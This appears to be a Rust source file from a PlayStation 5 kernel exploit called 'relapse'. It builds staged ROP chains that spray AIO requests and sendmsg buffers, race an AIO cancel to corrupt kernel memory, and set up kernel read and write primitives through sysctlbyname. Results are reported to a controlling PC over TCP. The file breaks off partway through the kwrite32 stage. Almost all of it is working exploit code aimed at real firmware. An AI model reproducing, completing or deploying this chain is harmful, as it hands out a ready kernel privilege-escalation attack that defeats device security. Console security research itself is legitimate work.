use tracing::{debug, info};

use crate::firmware::Firmware;
use crate::rop::builder::RopBuilder;
use crate::rop::{AF_UNIX, AIO_REQ_SIZE, SOCK_STREAM};

use super::offsets::{RelapseOffsets, RelapseTune};

pub struct SprayTestParams<'a> {
    pub group_count: usize,
    pub group_ids_data: &'a [u8],
    pub cancel_index: usize,
    pub spray_fd: u64,
    pub target_kaddr: u64,
    pub mutex_kaddr: u64,
    pub name: &'a str,
    pub num_reqs: usize,
    pub test_value: u32,
    pub spray_count: usize,
}

/// Shared state and all stage_* builders for the relapse exploit.
///
/// Each stage method builds a self-contained ROP chain that the PS5 executes,
/// then sends results back to the PC over the TCP back-channel.
pub struct RelapseStages {
    pub n: u64,
    pub lc: u64,
    pub lk: u64,
    pub kbase: u64,
    pub fw: Firmware,
    pub ro: RelapseOffsets,
    pub tune: RelapseTune,
    pub scratch: u64,
    pub conn_fd_loc: u64,
    pub reload_size: u64,
    pub diag: bool,
    pub chain_a: u64,
    pub chain_b: u64,
    pub next_dest: ChainDest,
    pub spray_fd: Option<u64>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ChainDest {
    A,
    B,
}

impl RelapseStages {
    pub fn cur_dest(&self) -> u64 {
        match self.next_dest {
            ChainDest::B => self.chain_b,
            ChainDest::A => self.chain_a,
        }
    }

    pub fn other_dest(&self) -> u64 {
        match self.next_dest {
            ChainDest::B => self.chain_a,
            ChainDest::A => self.chain_b,
        }
    }

    pub fn reload_dest(&self) -> u64 {
        self.other_dest()
    }

    pub fn kaddr(&self, rva: u64) -> u64 {
        self.kbase + rva
    }

    fn new_rop(&self) -> RopBuilder {
        let dest = self.cur_dest();
        let mut r = RopBuilder::new(self.n, self.lc, self.lk, dest + 0x50, self.fw.clone());
        r.set_conn_fd_loc(self.conn_fd_loc);
        r
    }

    fn diag_marker(&self, r: &mut RopBuilder, tag: &[u8]) {
        if self.diag {
            let mut padded = [b'_'; 8];
            let len = tag.len().min(8);
            padded[..len].copy_from_slice(&tag[..len]);
            r.notif_tcp_later(padded);
        }
    }

    fn load_addr(&self) -> u64 {
        self.lc + self.fw.lc.load_rdi
    }

    fn emit_aio_read_on_fd(
        &self,
        r: &mut RopBuilder,
        fd_addr: u64,
        req_buf: u64,
        sink_buf: u64,
        id_out: u64,
    ) {
        let load = self.load_addr();
        r.pop_rax(0);
        r.pop_rdi(req_buf);
        r.store();
        r.pop_rax(1);
        r.pop_rdi(req_buf + 0x08);
        r.store();
        r.pop_rax(sink_buf);
        r.pop_rdi(req_buf + 0x10);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(req_buf + 0x18);
        r.store();
        r.pop_rdi(fd_addr);
        r.qw(load);
        r.pop_rdi(req_buf + 0x20);
        r.store();
        r.align();
        r.pop_rdi(req_buf);
        r.pop_rdx(3);
        r.pop_rsi(1);
        r.pop_rcx(id_out);
        r.call_lk(self.fw.lk.aio_submit_read);
    }

    fn emit_socketpair_aio(
        &self,
        r: &mut RopBuilder,
        pair_addr: u64,
        req_buf: u64,
        sink_buf: u64,
        id_out: u64,
    ) {
        let load = self.load_addr();
        r.align();
        r.pop_rdi(AF_UNIX as u64);
        r.pop_rdx(0);
        r.pop_rsi(SOCK_STREAM as u64);
        r.pop_rcx(pair_addr);
        r.call_lk(self.fw.lk.socketpair);
        r.pop_rax(0);
        r.pop_rdi(req_buf);
        r.store();
        r.pop_rax(1);
        r.pop_rdi(req_buf + 0x08);
        r.store();
        r.pop_rax(sink_buf);
        r.pop_rdi(req_buf + 0x10);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(req_buf + 0x18);
        r.store();
        r.pop_rdi(pair_addr);
        r.qw(load);
        r.pop_rdi(req_buf + 0x20);
        r.store();
        r.align();
        r.pop_rdi(req_buf);
        r.pop_rdx(3);
        r.pop_rsi(1);
        r.pop_rcx(id_out);
        r.call_lk(self.fw.lk.aio_submit_read);
    }

    #[allow(dead_code)]
    fn emit_cpuset_jop(&self, r: &mut RopBuilder, syscall_nr: u64, mask_addr: u64) {
        let clean_syscall = self.lk + self.fw.lk.clean_syscall;
        r.align();
        r.set_r8(mask_addr);
        r.pop_rax(syscall_nr);
        r.pop_rdi(3);
        r.pop_rdx(0xFFFFFFFFFFFFFFFF);
        r.pop_rsi(1);
        r.pop_rcx(0x10);
        r.qw(clean_syscall);
    }

    // ═══════════════════════════════════════════════════════════════
    // Stages
    // ═══════════════════════════════════════════════════════════════

    pub fn stage_park(&self) -> Vec<u8> {
        info!("Stage: park");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:PARK! ");
        r.halt();
        r.build(false)
    }

    pub fn stage_getpid(&self) -> Vec<u8> {
        info!("Stage: getpid");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:GETPID");
        r.align();
        r.call_lk(self.fw.lk.getpid);
        r.pop_rdi(self.scratch + 0x1F00);
        r.store();
        let bs = r.tcp_send(8);
        r.set(bs, self.scratch + 0x1F00);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_relocate_workarea(&self, size: u64) -> Vec<u8> {
        info!(size = format_args!("{size:#x}"), "Stage: relocate_workarea");
        let mut r = self.new_rop();
        let lk = &self.fw.lk;

        let reloc_marker = if self.diag {
            r.align();
            Some(r.notif_slot())
        } else {
            None
        };
        self.diag_marker(&mut r, b"S:RELOC ");

        // mmap(NULL, size, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0)
        r.align();
        r.set_r8(0xFFFFFFFF);
        r.pop_rdi(0);
        r.pop_rdx(3); // PROT_READ | PROT_WRITE
        r.pop_rsi(size);
        r.pop_rcx(0x1002); // MAP_PRIVATE | MAP_ANON
        r.call_lk(lk.mmap);
        let result_store_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.store();
        self.diag_marker(&mut r, b"R:MMAPOK");

        let send_buf_slot = r.tcp_send(8);

        // Receive 8-byte destination from host
        r.align();
        let fd_copy_dst = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(8);
        r.pop_rsi(self.conn_fd_loc);
        r.call_n(self.fw.sn.plt_memcpy);
        self.diag_marker(&mut r, b"R:FDCPY ");

        r.align();
        r.set_r8(0);
        r.pop_rax(0x1D); // recvfrom
        let selected_fd_slot = r.target();
        r.pop_rdi(0);
        r.pop_rdx(8);
        let selected_buf_slot = r.pos() + 8;
        r.pop_rsi(0);
        r.pop_rcx(0x40); // MSG_WAITALL
        r.qw(self.lk + lk.clean_syscall);
        self.diag_marker(&mut r, b"R:SELREC");
        r.set(fd_copy_dst, r.addr(selected_fd_slot));

        let cp = if self.diag {
            Some(b"R:" as &[u8])
        } else {
            None
        };
        let source_slots = r.reload_loop_selected(self.reload_size, Some(self.conn_fd_loc), cp);

        let result_data = r.zeros(8);
        let selected_data = r.zeros(8);
        r.set(result_store_slot, r.addr(result_data));
        r.set(send_buf_slot, r.addr(result_data));
        r.set(selected_buf_slot, r.addr(selected_data));
        for slot in source_slots {
            r.set(slot, r.addr(selected_data));
        }
        if let Some(marker) = reloc_marker {
            let msg = r.place(b"RELAPSE RELOC\0");
            r.set(marker, r.addr(msg));
        }
        r.build(false)
    }

    pub fn stage_copy_conn_fd(&self, new_fd_loc: u64) -> Vec<u8> {
        info!(
            dest = format_args!("{new_fd_loc:#x}"),
            "Stage: copy_conn_fd"
        );
        let mut r = self.new_rop();

        let copy_marker = if self.diag {
            r.align();
            Some(r.notif_slot())
        } else {
            None
        };
        self.diag_marker(&mut r, b"S:COPYF ");
        r.pop_rdi(new_fd_loc);
        r.pop_rdx(8);
        r.pop_rsi(self.conn_fd_loc);
        r.call_n(self.fw.sn.plt_memcpy);

        let send_buf_slot = r.tcp_send(8);
        r.set(send_buf_slot, new_fd_loc);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        if let Some(marker) = copy_marker {
            let msg = r.place(b"RELAPSE COPYFD\0");
            r.set(marker, r.addr(msg));
        }
        r.build(false)
    }

    pub fn stage_park_workers(&self, batch_idx: u32, n_per_batch: u32) -> Vec<u8> {
        info!(batch = batch_idx, n = n_per_batch, "Stage: park_workers");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:PARK_W");
        let s = self.scratch;
        let park_fd_addr = s + 0x700;
        let pair_buf = s + 0x710;
        let req_buf = s + 0x720;
        let sink_buf = s + 0x760;
        let park_ids = s + 0x780;

        if batch_idx == 0 {
            let load = self.load_addr();
            r.align();
            r.pop_rdi(AF_UNIX as u64);
            r.pop_rdx(0);
            r.pop_rsi(SOCK_STREAM as u64);
            r.pop_rcx(pair_buf);
            r.call_lk(self.fw.lk.socketpair);
            r.pop_rdi(pair_buf);
            r.qw(load);
            r.pop_rdi(park_fd_addr);
            r.store();
        }

        for i in 0..n_per_batch {
            self.emit_aio_read_on_fd(
                &mut r,
                park_fd_addr,
                req_buf,
                sink_buf,
                park_ids + (batch_idx * n_per_batch + i) as u64 * 4,
            );
        }

        r.pop_rax(0x0BADC0DE + batch_idx as u64);
        r.pop_rdi(s + 0x1F20);
        r.store();
        let buf_slot = r.tcp_send(4);
        r.set(buf_slot, s + 0x1F20);
        let buf_slot2 = r.tcp_send(8);
        r.set(buf_slot2, pair_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_setup_batch(&self, batch_idx: usize, n_per_batch: usize) -> Vec<u8> {
        let n = n_per_batch;
        info!(batch = batch_idx, pairs = n, "Stage: setup_batch");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:SETUP_");
        let s = self.scratch;
        let pair_buf = s + (batch_idx * n * 8) as u64;
        let sink_buf = s + 0x800;
        let req_buf = s + 0x840;
        let claim_ids = s + 0x900;
        let states_buf = s + 0xB00;

        for i in 0..n {
            self.emit_socketpair_aio(
                &mut r,
                pair_buf + (i * 8) as u64,
                req_buf,
                sink_buf,
                claim_ids + (i * 4) as u64,
            );
        }

        r.sleep(200000);
        r.align();
        r.pop_rdi(claim_ids);
        r.pop_rdx(states_buf);
        r.pop_rsi(n as u64);
        r.call_lk(self.fw.lk.aio_multi_poll.unwrap());

        r.pop_rax(n as u64);
        r.pop_rdi(s + 0x1F20);
        r.store();
        let buf_slot = r.tcp_send(4);
        r.set(buf_slot, s + 0x1F20);
        let buf_slot2 = r.tcp_send(n as u64 * 4);
        r.set(buf_slot2, claim_ids);
        let buf_slot3 = r.tcp_send(n as u64 * 4);
        r.set(buf_slot3, states_buf);
        let buf_slot4 = r.tcp_send(n as u64 * 8);
        r.set(buf_slot4, pair_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_race_load(
        &self,
        group_ids_data: &[u8],
        group_count: usize,
        target1_rva: u64,
        target2_rva: u64,
    ) -> Vec<u8> {
        info!("Stage: race_load");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:RACE_L");
        let s = self.scratch;
        let t = &self.tune;
        let nodes_buf = s + 0xC00;
        let group_ids_addr = s + 0x1200;
        let timeout_buf = s + 0x1F00;
        let template = s + 0x1F30;
        let req_size = AIO_REQ_SIZE as u64;
        let n_reqs = t.requests;

        for i in 0..group_count {
            let gid = u32::from_le_bytes(group_ids_data[i * 4..(i + 1) * 4].try_into().unwrap());
            r.pop_rax(gid as u64);
            r.pop_rdi(group_ids_addr + (i * 4) as u64);
            r.store();
        }
        r.pop_rax(t.wait_timeout_us);
        r.pop_rdi(timeout_buf);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(timeout_buf + 8);
        r.store();

        r.pop_rax(0);
        r.pop_rdi(template);
        r.store();
        r.pop_rdi(template + 0x08);
        r.store();
        r.pop_rdi(template + 0x10);
        r.store();
        r.pop_rdi(template + 0x18);
        r.store();
        r.pop_rax(0xFFFFFFFF);
        r.pop_rdi(template + 0x20);
        r.store();

        for i in 0..n_reqs {
            r.align();
            r.pop_rdi(nodes_buf + i as u64 * req_size);
            r.pop_rdx(req_size);
            r.pop_rsi(template);
            r.call_n(self.fw.sn.plt_memcpy);
        }

        r.pop_rax(self.kaddr(target1_rva));
        r.pop_rdi(nodes_buf);
        r.store();
        r.pop_rax(self.kaddr(target2_rva));
        r.pop_rdi(nodes_buf + 0x08);
        r.store();
        r.pop_rax(self.kaddr(self.ro.node_mutex));
        r.pop_rdi(nodes_buf + 0x10);
        r.store();

        r.pop_rax(0x0ACE0001);
        r.pop_rdi(s + 0x1F20);
        r.store();
        let buf_slot = r.tcp_send(4);
        r.set(buf_slot, s + 0x1F20);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_race_fire(&self, group_count: usize, skip_aio_spray: bool) -> Vec<u8> {
        let label = if skip_aio_spray { "sendmsg" } else { "full" };
        info!(mode = label, "Stage: race_fire");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:RACE_F");
        let s = self.scratch;
        let t = &self.tune;
        let nodes_buf = s + 0xC00;
        let group_ids_addr = s + 0x1200;
        let states_buf = s + 0x1400;
        let spray_ids = s + 0x1600;
        let n_reqs = t.requests;
        let churn_size = n_reqs * 0x38;
        let churn_req = (0x80000000 | ((churn_size as u64) << 16) | 0x4101) & 0xFFFFFFFF;

        for _ in 0..t.churn_before {
            r.ioctl_n(0xFFFFFFFF, churn_req, nodes_buf);
        }

        let timeout_buf = s + 0x1F00;
        r.aio_multi_wait_mode0(group_ids_addr, group_count as u64, states_buf, timeout_buf);
        r.pop_rdi(s + 0x1F20);
        r.store();

        for _ in 0..t.churn_after {
            r.ioctl_n(0xFFFFFFFF, churn_req, nodes_buf);
        }

        if !skip_aio_spray {
            for i in 0..t.sprays {
                r.align();
                r.pop_rdi(nodes_buf);
                r.pop_rdx(3);
                r.pop_rsi(n_reqs as u64);
                r.pop_rcx(spray_ids + (i * n_reqs * 4) as u64);
                r.call_lk(self.fw.lk.aio_submit_read);
                if i == 0 {
                    r.pop_rdi(s + 0x1F24);
                    r.store();
                }
            }
        }

        r.align();
        r.pop_rdi(group_ids_addr);
        r.pop_rdx(states_buf);
        r.pop_rsi(group_count as u64);
        r.call_lk(self.fw.lk.aio_multi_poll.unwrap());

        let rv_slot = r.tcp_send(8);
        r.set(rv_slot, s + 0x1F20);
        let st_slot = r.tcp_send(group_count as u64 * 4);
        r.set(st_slot, states_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_write_test(&self, name: &str, test_value: u32) -> Vec<u8> {
        info!(
            name,
            test_value = format_args!("0x{test_value:x}"),
            "Stage: write_test"
        );
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:WRITE_");
        let s = self.scratch;
        let out_buf = s + 0x1F00;
        let lenp = s + 0x1F10;
        let val_buf = s + 0x1F18;

        r.pop_rax(0);
        r.pop_rdi(out_buf);
        r.store();
        r.pop_rdi(out_buf + 4);
        r.store();
        r.pop_rax(4);
        r.pop_rdi(lenp);
        r.store();

        // Read current value
        r.align();
        let na_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(lenp);
        r.pop_rsi(out_buf);
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);
        r.pop_rdi(out_buf + 8);
        r.store();

        // Write test value
        r.pop_rax(test_value as u64);
        r.pop_rdi(val_buf);
        r.store();
        r.align();
        r.set_r8(4);
        let nw_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(0);
        r.pop_rsi(0);
        r.pop_rcx(val_buf);
        r.call_lk(self.fw.lk.sysctlbyname);

        // Read back
        r.pop_rax(4);
        r.pop_rdi(lenp);
        r.store();
        r.align();
        let nr_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(lenp);
        r.pop_rsi(out_buf + 4);
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);

        let buf_slot = r.tcp_send(12);
        r.set(buf_slot, out_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let name_off = r.place(&[name.as_bytes(), b"\0"].concat());
        r.set(na_slot, r.addr(name_off));
        r.set(nw_slot, r.addr(name_off));
        r.set(nr_slot, r.addr(name_off));
        r.build(false)
    }

    pub fn stage_cancel_read(
        &self,
        group_ids_data: &[u8],
        cancel_index: usize,
        name: &str,
    ) -> Vec<u8> {
        info!(cancel_index, "Stage: cancel + read");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:CANCEL");
        let s = self.scratch;
        let states_buf = s + 0xD00;
        let out_buf = s + 0x1F00;
        let lenp = s + 0x1F10;
        let gid = u32::from_le_bytes(
            group_ids_data[cancel_index * 4..(cancel_index + 1) * 4]
                .try_into()
                .unwrap(),
        );

        r.align();
        let cancel_rdi = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(states_buf);
        r.pop_rsi(1);
        r.call_lk(self.fw.lk.aio_multi_cancel.unwrap());
        r.pop_rdi(out_buf);
        r.store();

        r.pop_rax(4);
        r.pop_rdi(lenp);
        r.store();
        r.align();
        let na_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(lenp);
        r.pop_rsi(out_buf + 4);
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);

        let buf_slot = r.tcp_send(8);
        r.set(buf_slot, out_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let gid_off = r.place(&gid.to_le_bytes());
        let name_off = r.place(&[name.as_bytes(), b"\0"].concat());
        r.set(cancel_rdi, r.addr(gid_off));
        r.set(na_slot, r.addr(name_off));
        r.build(false)
    }

    pub fn stage_cancel_and_test(
        &self,
        group_ids_data: &[u8],
        cancel_index: usize,
        name: &str,
        test_value: u32,
    ) -> Vec<u8> {
        info!(cancel_index, "Stage: cancel + write_test");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:CANCEL");
        let s = self.scratch;
        let states_buf = s + 0xD00;
        let out_buf = s + 0x1F00;
        let lenp = s + 0x1F10;
        let val_buf = s + 0x1F18;
        let gid = u32::from_le_bytes(
            group_ids_data[cancel_index * 4..(cancel_index + 1) * 4]
                .try_into()
                .unwrap(),
        );

        r.align();
        let cancel_rdi = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(states_buf);
        r.pop_rsi(1);
        r.call_lk(self.fw.lk.aio_multi_cancel.unwrap());

        r.pop_rax(4);
        r.pop_rdi(lenp);
        r.store();
        r.align();
        let na_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(lenp);
        r.pop_rsi(out_buf);
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);

        r.pop_rax(test_value as u64);
        r.pop_rdi(val_buf);
        r.store();
        r.align();
        r.set_r8(4);
        let nw_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(0);
        r.pop_rsi(0);
        r.pop_rcx(val_buf);
        r.call_lk(self.fw.lk.sysctlbyname);

        r.pop_rax(4);
        r.pop_rdi(lenp);
        r.store();
        r.align();
        let nr_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(lenp);
        r.pop_rsi(out_buf + 4);
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);
        r.pop_rdi(out_buf + 8);
        r.store();

        let buf_slot = r.tcp_send(12);
        r.set(buf_slot, out_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let gid_off = r.place(&gid.to_le_bytes());
        let name_off = r.place(&[name.as_bytes(), b"\0"].concat());
        r.set(cancel_rdi, r.addr(gid_off));
        r.set(na_slot, r.addr(name_off));
        r.set(nw_slot, r.addr(name_off));
        r.set(nr_slot, r.addr(name_off));
        r.build(false)
    }

    pub fn stage_pin_cpu(&self, core: u32) -> Vec<u8> {
        info!(core, "Stage: pin_cpu");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:PIN_C_");
        let s = self.scratch;
        let clean_syscall = self.lk + self.fw.lk.clean_syscall;

        const SYS_CPUSET_SETAFFINITY: u64 = 0x1E8;
        const CPU_LEVEL_WHICH: u64 = 3;
        const CPU_WHICH_TID: u64 = 1;
        let cpuset_buf = s + 0xA00;
        r.pop_rax(1u64 << core);
        r.pop_rdi(cpuset_buf);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(cpuset_buf + 8);
        r.store();
        r.align();
        r.pop_rax(SYS_CPUSET_SETAFFINITY);
        r.set_args(CPU_LEVEL_WHICH, CPU_WHICH_TID, 0xFFFFFFFFFFFFFFFF, Some(16));
        r.set_r8(cpuset_buf);
        r.qw(clean_syscall);

        const SYS_RTPRIO_THREAD: u64 = 0x1D2;
        const RTP_SET: u64 = 1;
        const RTP_PRIO_REALTIME: u64 = 2;
        let rtprio_buf = s + 0xA20;
        r.pop_rax((0x100 << 16) | RTP_PRIO_REALTIME);
        r.pop_rdi(rtprio_buf);
        r.store();
        r.align();
        r.pop_rax(SYS_RTPRIO_THREAD);
        r.set_args(RTP_SET, 0, rtprio_buf, None);
        r.qw(clean_syscall);

        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_unpin_cpu(&self) -> Vec<u8> {
        info!("Stage: unpin_cpu");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:UNPIN_");
        let s = self.scratch;
        let clean_syscall = self.lk + self.fw.lk.clean_syscall;

        const SYS_CPUSET_SETAFFINITY: u64 = 0x1E8;
        let cpuset_buf = s + 0xA00;
        r.pop_rax(0xFFFFFFFFFFFFFFFF);
        r.pop_rdi(cpuset_buf);
        r.store();
        r.pop_rdi(cpuset_buf + 8);
        r.store();
        r.align();
        r.pop_rax(SYS_CPUSET_SETAFFINITY);
        r.set_args(3, 1, 0xFFFFFFFFFFFFFFFF, Some(16));
        r.set_r8(cpuset_buf);
        r.qw(clean_syscall);

        const SYS_RTPRIO_THREAD: u64 = 0x1D2;
        let rtprio_buf = s + 0xA20;
        r.pop_rax(0);
        r.pop_rdi(rtprio_buf);
        r.store();
        r.align();
        r.pop_rax(SYS_RTPRIO_THREAD);
        r.set_args(1, 0, rtprio_buf, None);
        r.qw(clean_syscall);

        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_race_fire_spray_and_test(&self, p: &SprayTestParams) -> Vec<u8> {
        let group_count = p.group_count;
        let group_ids_data = p.group_ids_data;
        let cancel_index = p.cancel_index;
        let spray_fd = p.spray_fd;
        let target_kaddr = p.target_kaddr;
        let mutex_kaddr = p.mutex_kaddr;
        let name = p.name;
        let num_reqs = p.num_reqs;
        let test_value = p.test_value;
        let spray_count = p.spray_count;
        info!(cancel_index, "Stage: race_fire_spray");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:RFSP__");
        let s = self.scratch;
        let group_ids_addr = s + 0x1200;
        let states_buf = s + 0x1400;
        let timeout_buf = s + 0x1F00;
        let clean_syscall = self.lk + self.fw.lk.clean_syscall;

        r.aio_multi_wait_mode0(group_ids_addr, group_count as u64, states_buf, timeout_buf);
        r.pop_rdi(s + 0x1F20);
        r.store();

        let iov_buf = s + 0xE00;
        let msghdr_buf = s + 0xD10;
        let waiter_size = num_reqs * 0x38;
        let iov_size = (waiter_size + 15) & !15;
        let iov_count = iov_size / 16;

        r.pop_rax(target_kaddr);
        r.pop_rdi(iov_buf);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(iov_buf + 0x08);
        r.store();
        r.pop_rax(mutex_kaddr);
        r.pop_rdi(iov_buf + 0x10);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(iov_buf + 0x18);
        r.store();

        r.pop_rax(0);
        r.pop_rdi(msghdr_buf);
        r.store();
        r.pop_rdi(msghdr_buf + 0x08);
        r.store();
        r.pop_rax(iov_buf);
        r.pop_rdi(msghdr_buf + 0x10);
        r.store();
        r.pop_rax(iov_count as u64);
        r.pop_rdi(msghdr_buf + 0x18);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(msghdr_buf + 0x20);
        r.store();
        r.pop_rdi(msghdr_buf + 0x28);
        r.store();

        const SYS_SENDMSG: u64 = 0x1C;
        for _ in 0..spray_count {
            r.align();
            r.pop_rax(SYS_SENDMSG);
            r.set_args(spray_fd, msghdr_buf, 0, None);
            r.qw(clean_syscall);
        }

        let gid = u32::from_le_bytes(
            group_ids_data[cancel_index * 4..(cancel_index + 1) * 4]
                .try_into()
                .unwrap(),
        );
        r.align();
        let cancel_rdi = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(states_buf);
        r.pop_rsi(1);
        r.call_lk(self.fw.lk.aio_multi_cancel.unwrap());

        let out_buf = s + 0x1F00;
        let lenp = s + 0x1F10;
        let val_buf = s + 0x1F18;
        r.pop_rax(4);
        r.pop_rdi(lenp);
        r.store();
        r.align();
        let na_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(lenp);
        r.pop_rsi(out_buf);
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);
        r.pop_rax(test_value as u64);
        r.pop_rdi(val_buf);
        r.store();
        r.align();
        r.set_r8(4);
        let nw_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(0);
        r.pop_rsi(0);
        r.pop_rcx(val_buf);
        r.call_lk(self.fw.lk.sysctlbyname);
        r.pop_rax(4);
        r.pop_rdi(lenp);
        r.store();
        r.align();
        let nr_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(lenp);
        r.pop_rsi(out_buf + 4);
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);
        r.pop_rdi(out_buf + 8);
        r.store();

        let buf_slot = r.tcp_send(12);
        r.set(buf_slot, out_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let gid_off = r.place(&gid.to_le_bytes());
        let name_off = r.place(&[name.as_bytes(), b"\0"].concat());
        r.set(cancel_rdi, r.addr(gid_off));
        r.set(na_slot, r.addr(name_off));
        r.set(nw_slot, r.addr(name_off));
        r.set(nr_slot, r.addr(name_off));
        r.build(false)
    }

    // ── Kernel R/W stages ──

    pub fn stage_kread_batch(&self, addrs: &[u64]) -> Vec<u8> {
        info!(count = addrs.len(), "Stage: kread_batch");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:KREAD_");
        let s = self.scratch;
        let result_buf = s + 0x1E00;
        let lenp = s + 0x1F10;
        let mut name_a_slots = Vec::new();
        let mut name_b_slots = Vec::new();
        let mut val_slots: Vec<(usize, u32)> = Vec::new();

        for (i, &addr) in addrs.iter().enumerate() {
            let lo = (addr & 0xFFFFFFFF) as u32;
            let out_off = result_buf + (i * 8) as u64;
            r.align();
            r.set_r8(4);
            let na_slot = r.pos() + 8;
            r.pop_rdi(0);
            r.pop_rdx(0);
            r.pop_rsi(0);
            let va_slot = r.pos() + 8;
            r.pop_rcx(0);
            r.call_lk(self.fw.lk.sysctlbyname);
            name_a_slots.push(na_slot);
            val_slots.push((va_slot, lo));

            r.pop_rax(4);
            r.pop_rdi(lenp);
            r.store();
            r.align();
            let nb_slot = r.pos() + 8;
            r.pop_rdi(0);
            r.pop_rdx(lenp);
            r.pop_rsi(out_off);
            r.pop_rcx(0);
            r.call_lk(self.fw.lk.sysctlbyname);
            name_b_slots.push(nb_slot);
        }

        let buf_slot = r.tcp_send(addrs.len() as u64 * 8);
        r.set(buf_slot, result_buf);
        r.sleep(5000);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let name_a_off = r.place(b"kern.smp.cpus\0");
        let name_b_off = r.place(b"kern.smp.maxcpus\0");
        for s in &name_a_slots {
            r.set(*s, r.addr(name_a_off));
        }
        for s in &name_b_slots {
            r.set(*s, r.addr(name_b_off));
        }
        for (va_slot, lo) in &val_slots {
            let voff = r.place(&lo.to_le_bytes());
            r.set(*va_slot, r.addr(voff));
        }
        r.build(false)
    }

    pub fn stage_kwrite32(&self, addr: u64, value: u32) -> Vec<u8> {
        debug!(
            addr = format_args!("0x{addr:x}"),
            value = format_args!("0x{value:x}"),
            "Stage: kwrite32"
        );
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:KWRITE");
        let s = self.scratch;

        r.align();
        r.set_r8(4);
        let na_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(0);
        r.pop_rsi(0);
        let va_slot = r.pos() + 8;
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);
        r.align();
        r.set_r8(4);
        let nb_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(0);
        r.pop_rsi(0);
        let vw_slot = r.pos() + 8;
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);

        r.pop_rax(1);
        r.pop_rdi(s + 0x1F20);
        r.store();
        let buf_slot = r.tcp_send(1);
        r.set(buf_slot, s + 0x1F20);
        r.sleep(5000);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let name_a_off = r.place(b"kern.smp.cpus\0");
        let name_b_off = r.place(b"kern.smp.maxcpus\0");
        let val_lo_off = r.place(&(addr as u32).to_le_bytes());
        let val_wr_off = r.place(&value.to_le_bytes());
